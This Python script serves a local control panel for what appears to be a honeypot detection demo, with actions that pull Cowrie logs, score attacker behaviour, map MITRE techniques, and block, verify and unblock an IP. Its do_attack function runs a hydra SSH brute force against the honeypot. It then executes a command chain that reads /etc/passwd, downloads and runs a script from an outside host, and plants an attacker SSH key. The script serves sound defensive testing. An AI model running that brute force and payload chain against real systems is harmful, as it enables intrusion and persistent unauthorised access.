#!/usr/bin/env python3
"""Honeycomb control panel: a web page whose buttons drive the real pipeline.

    python scripts/demo_gui.py            # serves http://127.0.0.1:8088
    HONEYPOT_IP=100.110.169.1 python scripts/demo_gui.py

The page (scripts/demo_gui.html) shows the score, decision, MITRE techniques and
block status; this server answers its buttons by running the SAME commands you
would type (honeycomb run / approve / verify / report, and a real hydra+ssh
attack). The page and the Streamlit dashboard read the same database, so the
dashboard updates after each action.

Prepare once (needs sudo): sudo scripts/setup_block_rule.sh
"""
import collections
import json
import os
import sqlite3
import subprocess
import sys
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.abspath(os.path.join(HERE, ".."))
sys.path.insert(0, ROOT)
os.chdir(ROOT)  # config/scoring.yaml, data/, reports/ are relative to the repo

IP = os.environ.get("HONEYPOT_IP", "100.110.169.1")
PORT = int(os.environ.get("HONEYPOT_PORT", "2222"))
OPEN_PORT = int(os.environ.get("HONEYPOT_OPEN_PORT", "2223"))
DB = os.environ.get("HONEYCOMB_DB", "data/honeycomb.db")
RAW = "data/raw/cowrie.json"
CONTAINER = os.environ.get("COWRIE_CONTAINER", "honeycomb-cowrie")
ANALYST = os.environ.get("HONEYCOMB_ANALYST", "Honeycomb Team")
DASHBOARD_URL = os.environ.get("DASHBOARD_URL", "http://localhost:8501")
BIND = os.environ.get("PANEL_BIND", "127.0.0.1")
BIND_PORT = int(os.environ.get("PANEL_PORT", "8088"))
LOCK = threading.Lock()   # one pipeline/attack at a time


def _run(cmd, timeout):
    try:
        p = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)
        return (p.stdout or "") + (p.stderr or ""), p.returncode
    except subprocess.TimeoutExpired as e:
        return (e.stdout or "") + (e.stderr or "") + "\n[timed out]", 124
    except OSError as e:
        return f"[could not run {cmd[0]}: {e}]", 127


def pull_log():
    os.makedirs("data/raw", exist_ok=True)
    py = ("import sys;sys.stdout.write(open('/cowrie/cowrie-git/var/log/cowrie/cowrie.json').read())")
    out, rc = _run(["docker", "exec", CONTAINER, "python", "-c", py], 30)
    if rc == 0 and out:
        with open(RAW, "w") as f:
            f.write(out)
    return rc == 0


# ---- the actions -----------------------------------------------------------
def do_attack(port):
    pw = "/tmp/hc_pw.txt"
    with open(pw, "w") as f:
        f.write("123456\npassword\nqwerty\nletmein\nadmin\ntoor\n12345678\nabc123\n")
    out, _ = _run(["hydra", "-l", "admin", "-P", pw, "-s", str(port),
                   "ssh://%s" % IP, "-t", "4", "-W", "2"], 90)
    cmds = ("uname -a; cat /etc/passwd; wget http://198.51.100.9/update.sh; "
            "chmod +x update.sh; ./update.sh; "
            "echo 'ssh-rsa AAAAB3Nz attacker@vm' >> ~/.ssh/authorized_keys")
    sout, _ = _run(["sshpass", "-p", "s3cr3t", "ssh", "-p", str(port),
                    "-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null",
                    "-o", "ConnectTimeout=8", "root@%s" % IP, cmds], 45)
    text = out + "\n" + sout
    blocked = "timed out" in text.lower() or "connection refused" in text.lower()
    return {"tone": "ok" if blocked else "warn",
            "summary": ("Blocked: the attacker could not reach port %d" % port) if blocked
                       else "Attacker got in on port %d and ran commands" % port,
            "command": "hydra -l admin -P pw.txt ssh://%s:%d  +  ssh root@%s" % (IP, port, IP),
            "output": text.strip()}


def do_analyze():
    pull_log()
    from honeycomb.src.pipeline import run_pipeline
    from honeycomb.src.behavior import detect_behaviors
    results = run_pipeline(RAW, DB, enrich=False, out=lambda *a: None)
    res = next((r for r in results if r["ip"] == IP), None)
    techs = {}
    conn = sqlite3.connect(DB)
    conn.row_factory = sqlite3.Row
    rows = conn.execute("SELECT * FROM events WHERE src_ip=? AND session_id IS NOT NULL "
                        "ORDER BY ts_utc", (IP,)).fetchall()
    conn.close()
    sess = collections.defaultdict(list)
    for r in rows:
        sess[r["session_id"]].append(dict(r))
    for sid, evs in sess.items():
        for h in detect_behaviors(evs, sid):
            techs[h["technique_id"]] = h["behavior"]
    mitre = [[t, techs[t].replace("_", " ").title()] for t in sorted(techs)]
    evidence = []
    for e in (res["evidence"] if res else []):
        name = e["reason"].split(":")[0].strip()
        rules = []
        if "behaviors" in e["reason"]:
            rules = [x.strip() for x in e["reason"].split("behaviors", 1)[1].split(",") if x.strip()]
        evidence.append({"name": name, "points": e["points"], "rules": rules})
    score = res["score"] if res else 0
    decision = res["action"] if res else "LOG"
    lines = "\n".join("  +%-3d %-20s [%s]" % (e["points"], e["name"], ", ".join(e["rules"]))
                      for e in evidence)
    return {"tone": "info",
            "summary": "Scored %d - %s" % (score, decision),
            "command": "python -m honeycomb run --input %s --db %s --no-enrich" % (RAW, DB),
            "output": "%s\nscore: %d / 100   decision: %s" % (lines, score, decision),
            "analysis": {"score": score, "decision": decision, "evidence": evidence, "mitre": mitre}}


def do_block():
    from honeycomb.src.decisions import approve, ApproveRefused
    try:
        d = approve(DB, IP, ANALYST, "live brute-force, file download and persistence",
                    enrich=False)
    except ApproveRefused as e:
        return {"tone": "bad", "summary": str(e), "command": "python -m honeycomb approve",
                "output": str(e)}
    ok = d["block_result"] == "blocked"
    return {"tone": "ok" if ok else "warn",
            "summary": "Approved by %s - %s %s" % (ANALYST, IP, d["block_result"]),
            "command": 'python -m honeycomb approve %s --by "%s" --reason "..."' % (IP, ANALYST),
            "output": "APPROVED %s  score=%s  by=%s\nblock: %s" % (
                IP, d["score"], d["approved_by"], d["block_result"]),
            "analysis": {"score": d["score"], "decision": "BLOCK_CANDIDATE",
                         "who": d["approved_by"], "when": d["decided_at"]}}


def do_verify():
    from honeycomb.src.blocking import verify_ip, BlockingError
    try:
        v = verify_ip(IP)
    except (BlockingError, ValueError) as e:
        return {"tone": "bad", "summary": "Could not verify: %s" % e,
                "command": "python -m honeycomb verify %s" % IP, "output": str(e)}
    if not v["blocked"]:
        return {"tone": "bad", "summary": "%s is NOT blocked" % IP,
                "command": "python -m honeycomb verify %s" % IP, "output": "NOT BLOCKED %s" % IP}
    return {"tone": "ok",
            "summary": "Blocked - %d packets dropped" % v["packets"],
            "command": "python -m honeycomb verify %s" % IP,
            "output": "%s  BLOCKED  packets=%d bytes=%d  expires_in=%ss" % (
                IP, v["packets"], v["bytes"], v["expires_in"])}


def do_unblock():
    from honeycomb.src.blocking import unblock_ip, BlockingError
    try:
        unblock_ip(IP)
    except (BlockingError, ValueError) as e:
        return {"tone": "bad", "summary": "Unblock failed: %s" % e,
                "command": "python -m honeycomb ... unblock", "output": str(e)}
    return {"tone": "ok", "summary": "Rolled back - %s can reach the honeypot again" % IP,
            "command": "block_ip.sh unblock %s" % IP, "output": "removed %s from the block list" % IP}


def do_report():
    from honeycomb.src.report import build_report
    try:
        md = build_report(DB, IP, enrich=False)
    except KeyError as e:
        return {"tone": "warn", "summary": str(e.args[0]),
                "command": "python -m honeycomb report %s" % IP, "output": str(e.args[0])}
    os.makedirs("reports", exist_ok=True)
    path = os.path.join("reports", "%s.md" % IP)
    with open(path, "w") as f:
        f.write(md)
    return {"tone": "info", "summary": "Incident report written to %s" % path,
            "command": "python -m honeycomb report %s --output %s" % (IP, path),
            "output": md[:1800]}


def do_status():
    from honeycomb.src.blocking import verify_ip, BlockingError
    try:
        v = verify_ip(IP)
        return {"blocked": v["blocked"], "drops": v["packets"],
                "expires_in": v["expires_in"], "known": True}
    except (BlockingError, ValueError):
        return {"blocked": False, "drops": 0, "expires_in": None, "known": False}


ACTIONS = {"attack2222": lambda: do_attack(PORT), "attack2223": lambda: do_attack(OPEN_PORT),
           "analyze": do_analyze, "block": do_block, "verify": do_verify,
           "unblock": do_unblock, "report": do_report}


def page():
    with open(os.path.join(HERE, "demo_gui.html"), encoding="utf-8") as f:
        html = f.read()
    return html.replace("__DASHBOARD_URL__", DASHBOARD_URL).replace("100.110.169.1", IP)


class Handler(BaseHTTPRequestHandler):
    def _send(self, code, body, ctype="application/json"):
        data = body.encode("utf-8") if isinstance(body, str) else body
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def do_GET(self):
        if self.path.split("?")[0] in ("/", "/index.html"):
            return self._send(200, page(), "text/html; charset=utf-8")
        if self.path.startswith("/api/status"):
            return self._send(200, json.dumps(do_status()))
        self._send(404, json.dumps({"error": "not found"}))

    def do_POST(self):
        name = self.path.strip("/").split("/")[-1]
        fn = ACTIONS.get(name)
        if not fn:
            return self._send(404, json.dumps({"error": "unknown action %r" % name}))
        try:
            length = int(self.headers.get("Content-Length") or 0)
            if length:
                self.rfile.read(length)
        except (TypeError, ValueError):
            pass
        with LOCK:
            try:
                result = fn()
            except Exception as e:  # never 500 the demo; show the error on the page
                result = {"tone": "bad", "summary": "Action failed: %s" % e,
                          "command": name, "output": repr(e)}
        self._send(200, json.dumps(result))

    def log_message(self, *a):
        pass


def main():
    httpd = ThreadingHTTPServer((BIND, BIND_PORT), Handler)
    print("Honeycomb panel on http://%s:%d   (honeypot %s:%d, db %s)" % (
        BIND, BIND_PORT, IP, PORT, DB))
    print("Open that URL in the browser. Ctrl+C to stop.")
    try:
        httpd.serve_forever()
    except KeyboardInterrupt:
        print("\nstopped")


if __name__ == "__main__":
    main()
